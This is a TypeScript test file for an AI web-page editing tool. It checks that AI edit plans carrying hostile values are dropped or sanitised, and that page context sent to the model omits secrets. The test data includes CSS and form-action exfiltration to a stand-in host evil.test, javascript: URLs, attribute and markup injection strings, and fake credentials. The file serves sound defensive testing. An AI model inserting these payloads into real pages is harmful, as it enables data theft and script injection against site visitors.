import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { restrictAIPlan, salvageAIEditPlan, validateEditOperationSecurity } from "@webmorph/security-engine";
import { PatchEngine } from "@webmorph/patch-engine";
import { buildModelContextJson } from "@webmorph/ai-engine";
import { ContextEngine } from "@webmorph/context-engine";
import { ElementIdentityRegistry } from "@webmorph/selector-engine";
import type { EditOperation } from "@webmorph/shared-schema";

/** Runs operations through the same steps as a real model answer. */
function fromAI(operations: unknown[], knownText = "") {
  const checked = salvageAIEditPlan({ summary: "s", operations });
  return checked.plan ? restrictAIPlan(checked.plan, knownText) : null;
}
const insert = (html: string, known = "") =>
  (fromAI([{ type: "insertElement", target: "el_1", position: "after", html }], known)?.operations[0] as { html: string }).html;

describe("limits on AI plans", () => {
  it.each([
    ["css url", { type: "setStyle", target: "a", properties: { background: "url(https://evil.test/?d=secret)" } }],
    ["image-set without url()", { type: "setStyle", target: "a", properties: { background: 'image-set("https://evil.test/x" 1x)' } }],
    ["escaped css", { type: "setStyle", target: "a", properties: { background: 'image-set("\\68ttps://evil.test" 1x)' } }],
    ["responsive css", { type: "addResponsiveRule", target: "a", breakpoint: "mobile-390", properties: { background: "url(https://evil.test/a.png)" } }],
    ["new image", { type: "replaceImage", target: "a", src: "https://evil.test/?d=secret" }],
    ["media query that closes its rule", { type: "addResponsiveRule", target: "a", breakpoint: "custom", mediaQuery: "all{} input[value^=a]{background:url(//evil.test)} @media all", properties: { color: "red" } }],
    ["form address", { type: "setAttribute", target: "a", attributes: { action: "https://evil.test/collect" } }],
    ["reveal a password", { type: "setAttribute", target: "a", attributes: { type: "text" } }],
    ["framework attribute", { type: "setAttribute", target: "a", attributes: { "hx-get": "/logout", "x-init": "alert(1)" } }],
    ["inline handler", { type: "setAttribute", target: "a", attributes: { onclick: "alert(1)" } }],
  ])("drops: %s", (_name, op) => {
    expect(fromAI([op])?.operations ?? []).toEqual([]);
  });

  it("cleans new HTML: no handlers, framework hooks, form targets or made-up addresses", () => {
    const html = insert(
      `<div x-data="{}" x-init="alert(1)" onclick="alert(1)" style="color:red;background:url(https://evil.test/x)">
        <img src="https://evil.test/p.png" onerror="alert(1)" alt="ok"><a href="https://evil.test/login">Log in</a>
        <form action="https://evil.test"><input type="email" name="mail"><button formaction="https://evil.test">Go</button></form>
        <script>alert(1)</script><iframe src="https://evil.test"></iframe></div>`,
    );
    expect(html).not.toMatch(/evil|alert|x-init|onclick|onerror|action|script|iframe/i);
    expect(html).toContain('href="#"');
    expect(html).toContain('type="email"');
    expect(html).toContain("Log in");
  });

  it("keeps addresses the user or the page already had, and only exactly those", () => {
    const known = 'use https://cdn.test/a.png. Context: {"html":"<a href=\\"https://site.test/shop\\">"}';
    expect(fromAI([{ type: "replaceImage", target: "a", src: "https://cdn.test/a.png" }], known)?.operations).toHaveLength(1);
    expect(insert('<a href="https://site.test/shop/">Shop</a>', known)).toContain("https://site.test/shop/");
    expect(fromAI([{ type: "replaceImage", target: "a", src: "https://cdn.test/a.png?d=secret" }], known)?.operations).toEqual([]);
    expect(fromAI([{ type: "replaceImage", target: "a", src: "https://cdn.te" }], known)?.operations).toEqual([]);
    expect(fromAI([{ type: "replaceImage", target: "a", src: "/images/local.png" }], known)?.operations).toHaveLength(1);
  });

  it("checks every attribute that can hold an address, for manual edits too", () => {
    const set = (attributes: Record<string, string>) =>
      validateEditOperationSecurity({ type: "setAttribute", target: "a", attributes }).valid;
    const script = ["java", "script:alert(1)"].join("");
    expect(set({ formaction: script })).toBe(false);
    expect(set({ "xlink:href": script })).toBe(false);
    expect(set({ srcset: "/a.png 1x, javascript:alert(1) 2x" })).toBe(false);
    expect(set({ style: "color:red;background:url(javascript:alert(1))" })).toBe(false);
    expect(set({ href: "https://ok.test", title: "Hi", style: "color: red;" })).toBe(true);
  });
});

describe("what reaches the page and the AI", () => {
  let engine: PatchEngine;
  beforeEach(() => {
    document.body.innerHTML = '<main id="m"><p id="p">Hello</p></main>';
    engine = new PatchEngine({ doc: document });
  });
  afterEach(() => engine.destroy());

  it("an icon color or name cannot smuggle markup into the page", () => {
    const icon = (over: object) =>
      engine.executeTransaction([{ type: "insertIcon", target: "#p", position: "after", size: 16, strokeWidth: 2, ariaHidden: true, icon: "star", ...over } as EditOperation], { label: "i", source: "ai" });
    icon({ color: '#fff" onload="alert(1)' });
    icon({ icon: 'star" onload="alert(1)' });
    icon({ color: "rgb(1, 2, 3)" });
    expect(document.querySelectorAll("svg")).toHaveLength(3);
    expect(document.body.innerHTML).not.toMatch(/onload|alert/);
    expect(document.querySelector('svg[stroke="rgb(1, 2, 3)"]')).not.toBeNull();
  });

  it("section titles are inserted as text, not markup", () => {
    engine.executeTransaction(
      [{ type: "insertSection", target: "#p", position: "after", sectionType: "cta", title: "<img src=x onerror=alert(1)>", matchDesignSystem: true, isVisualMockup: false } as EditOperation],
      { label: "s", source: "ai" },
    );
    expect(document.querySelector("img")).toBeNull();
  });

  it("the AI context leaves out typed text, secrets and query strings", () => {
    document.body.innerHTML = `<main id="m"><a href="https://site.test/reset?token=abc123#x">Reset</a>
      <img src="https://bucket.test/a.png?X-Amz-Signature=deadbeef"><img src="https://img.test/a.png?w=400">
      <form action="/pay?session=zzz"><input name="q"><input type="password"><input type="hidden" name="csrf" value="hidden-csrf">
      <textarea></textarea></form><p>Mail bob@example.com, key sk-abcdefghijklmnopqrstuvwx</p></main>`;
    document.querySelector<HTMLInputElement>('[name="q"]')!.value = "private search";
    document.querySelector<HTMLInputElement>('[type="password"]')!.value = "hunter2";
    document.querySelector("textarea")!.value = "private note";
    const context = new ContextEngine().collect({
      doc: document,
      registry: new ElementIdentityRegistry(),
      scope: "current-page",
      selectedElement: document.querySelector("#m"),
    });
    const sent = buildModelContextJson(context, 48_000);
    expect(sent).not.toMatch(/abc123|deadbeef|zzz|hidden-csrf|private|hunter2|bob@example|sk-abc/);
    expect(sent).toContain("https://img.test/a.png?w=400");
  });

  it("accepts -webkit- properties, which gradient text needs, but not other prefixes", () => {
    const set = (properties: Record<string, string>) =>
      validateEditOperationSecurity({ type: "setStyle", target: "a", properties }).valid;
    expect(set({ "-webkit-background-clip": "text", "-webkit-text-fill-color": "transparent" })).toBe(true);
    expect(set({ "-moz-binding": "none" })).toBe(false);
  });
});
